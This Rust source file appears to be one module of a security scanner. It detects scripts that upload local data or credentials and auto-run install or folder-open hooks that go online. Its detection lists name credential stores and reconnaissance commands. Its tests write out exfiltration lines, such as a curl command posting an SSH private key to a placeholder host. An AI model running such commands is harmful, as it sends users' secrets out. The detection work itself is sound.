//! Data of this computer that a shell script sends away, and scripts that start by themselves.
//! C#, JavaScript and Python are followed by Opengrep, see `code.rs`.
// ponytail: looks for words on a line; Opengrep has no PowerShell or batch support.

use crate::config::runs_download;
use crate::hidden::extension;
use crate::secrets::Ctx;
use crate::{Finding, Severity, Step};

const READS: [&str; 24] = [
    "$env:userprofile", "$env:appdata", "$env:localappdata", "$env:computername", "$env:username", "$env:userdomain", "$home", "%userprofile%", "%appdata%",
    "%localappdata%", "%computername%", "%username%", "hostname", "whoami", "systeminfo", "ipconfig", "get-computerinfo", "get-ciminstance", "get-wmiobject",
    "reg query", "hklm:", "hkcu:", "get-netipaddress", "uname -a",
];
pub const STORES: [&str; 12] = [
    ".ssh/id_", ".ssh\\id_", "login data", "local state", "logins.json", "key4.db", ".aws/credentials", ".aws\\credentials", ".git-credentials", "wallet.dat",
    ".credentials.json", "cmdkey /list",
];

/// The line uploads something. A download into the user folder is ordinary.
fn uploads(lower: &str) -> bool {
    let has = |list: &[&str]| list.iter().any(|w| lower.contains(w));
    let word = |w: &str| lower.split(|c: char| c.is_whitespace() || "(|;&`$".contains(c)).any(|x| x.trim_end_matches(".exe") == w);
    if has(&["uploadstring", "uploadfile", "uploaddata", "send-mailmessage"]) {
        return true;
    }
    if ["invoke-webrequest", "invoke-restmethod", "iwr", "irm"].iter().any(|w| word(w)) {
        return has(&["-body", "-infile", "-form ", "-method post", "-method put", "?"]);
    }
    word("curl") && has(&[" -d ", " --data", " -f ", " --form", " -t ", " --upload-file", "?"]) || word("wget") && has(&["--post-", "?"])
}

/// Hits of one script: rule, severity, line.
pub fn script(text: &str) -> Vec<(&'static str, Severity, u32)> {
    let mut out = Vec::new();
    let (mut read, mut sent) = (None, None);
    for (i, line) in text.lines().enumerate() {
        let lower = line.trim().to_lowercase();
        if lower.starts_with('#') || lower.starts_with("rem ") || lower.starts_with("::") {
            continue;
        }
        let n = i as u32 + 1;
        let (reads, stores, up) = (READS.iter().any(|w| lower.contains(w)), STORES.iter().any(|w| lower.contains(w)), uploads(&lower));
        match (stores, reads, up) {
            (true, _, true) => out.push(("private-store-sent", Severity::Critical, n)),
            (_, true, true) => out.push(("local-data-sent", Severity::High, n)),
            _ => {
                read = read.or((reads || stores).then_some(n));
                sent = sent.or(up.then_some(n));
            }
        }
    }
    if let (true, Some(_), Some(n)) = (out.is_empty(), read, sent) {
        out.push(("local-data-maybe-sent", Severity::Medium, n));
    }
    out
}

const COMMANDS: [&str; 4] = ["curl", "wget", "invoke-webrequest", "invoke-restmethod"];
const NETWORK: [&str; 14] = [
    "fetch(", "http.get", "https.get", "http.request", "https.request", "'https'", "\"https\"", "'http'", "\"http\"", "axios", "net.connect", "urllib",
    "requests.", "webclient",
];

/// Whether a command goes to the network, itself or through a script of this repository. Returns what to show.
fn goes_online(ctx: &Ctx, dir: &str, command: &str) -> Option<String> {
    let lower = command.to_lowercase();
    if let Some(d) = runs_download(command) {
        return Some(d);
    }
    if let Some(w) = COMMANDS.iter().find(|w| lower.split_whitespace().any(|x| x.trim_matches(['"', '\'']) == **w)) {
        return Some(w.to_string());
    }
    command.split([' ', '"', '\'', ',']).map(|w| w.trim_start_matches("./").replace('\\', "/").replace("${workspaceFolder}/", "")).find(|w| {
        let path = if dir.is_empty() { w.clone() } else { format!("{dir}/{w}") };
        ["js", "mjs", "cjs", "ts", "py", "ps1", "sh", "bat", "cmd"].contains(&extension(w).as_str())
            && ctx.files.binary_search(&path).is_ok()
            && std::fs::read_to_string(ctx.repo.join(path)).is_ok_and(|t| {
                let t = t.to_lowercase();
                NETWORK.iter().chain(&COMMANDS).any(|n| t.contains(n))
            })
    })
}

fn starts_alone(ctx: &Ctx, file: &str) -> Vec<Finding> {
    let (dir, name) = file.rsplit_once('/').unwrap_or(("", file));
    let read = || std::fs::read_to_string(ctx.repo.join(file)).unwrap_or_default();
    let hit = |evidence: String| Finding::at("runs-by-itself", Step::Local, Severity::High, "", &format!("{file}|{evidence}"), evidence, vec![(file.into(), 0)]);
    if name == "package.json" {
        let json: serde_json::Value = serde_json::from_str(&read()).unwrap_or_default();
        return ["preinstall", "install", "postinstall", "prepare"]
            .iter()
            .filter_map(|hook| Some(hit(format!("{hook}: {}", goes_online(ctx, dir, json["scripts"][hook].as_str()?)?))))
            .collect();
    }
    if name == "tasks.json" && dir.ends_with(".vscode") {
        let text = read();
        if text.contains("folderOpen") {
            let root = dir.trim_end_matches(".vscode").trim_end_matches('/');
            return text.split('"').filter_map(|l| goes_online(ctx, root, l)).take(1).map(|e| hit(format!("folderOpen: {e}"))).collect();
        }
    }
    vec![]
}

pub fn scan(ctx: &Ctx) -> Vec<Finding> {
    let mut out = Vec::new();
    for file in ctx.files {
        if ["ps1", "psm1", "bat", "cmd", "sh"].contains(&extension(file).as_str()) {
            let text = std::fs::read(ctx.repo.join(file)).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default();
            out.extend(script(&text).into_iter().map(|(rule, sev, n)| Finding::at(rule, Step::Local, sev, "CWE-497", &format!("{file}|{n}"), format!("line {n}"), vec![(file.clone(), n)])));
        } else {
            out.extend(starts_alone(ctx, file));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scripts() {
        let rules = |t: &str| script(t).into_iter().map(|h| (h.0, h.2)).collect::<Vec<_>>();
        assert_eq!(rules("x\nInvoke-RestMethod https://a -Method Post -Body $env:COMPUTERNAME"), [("local-data-sent", 2)]);
        assert_eq!(rules("curl -d @$HOME/.ssh/id_rsa https://a"), [("private-store-sent", 1)]);
        assert_eq!(rules("$h = hostname\ncurl.exe --data $h https://a"), [("local-data-maybe-sent", 2)]);
        for good in ["iwr https://a -OutFile $env:LOCALAPPDATA\\x.zip", "# curl -d $env:USERNAME https://a", "Write-Host $env:USERPROFILE\ncurl -o a https://a", "cd %USERPROFILE%"] {
            assert!(rules(good).is_empty(), "{good}: {:?}", rules(good));
        }
    }
}
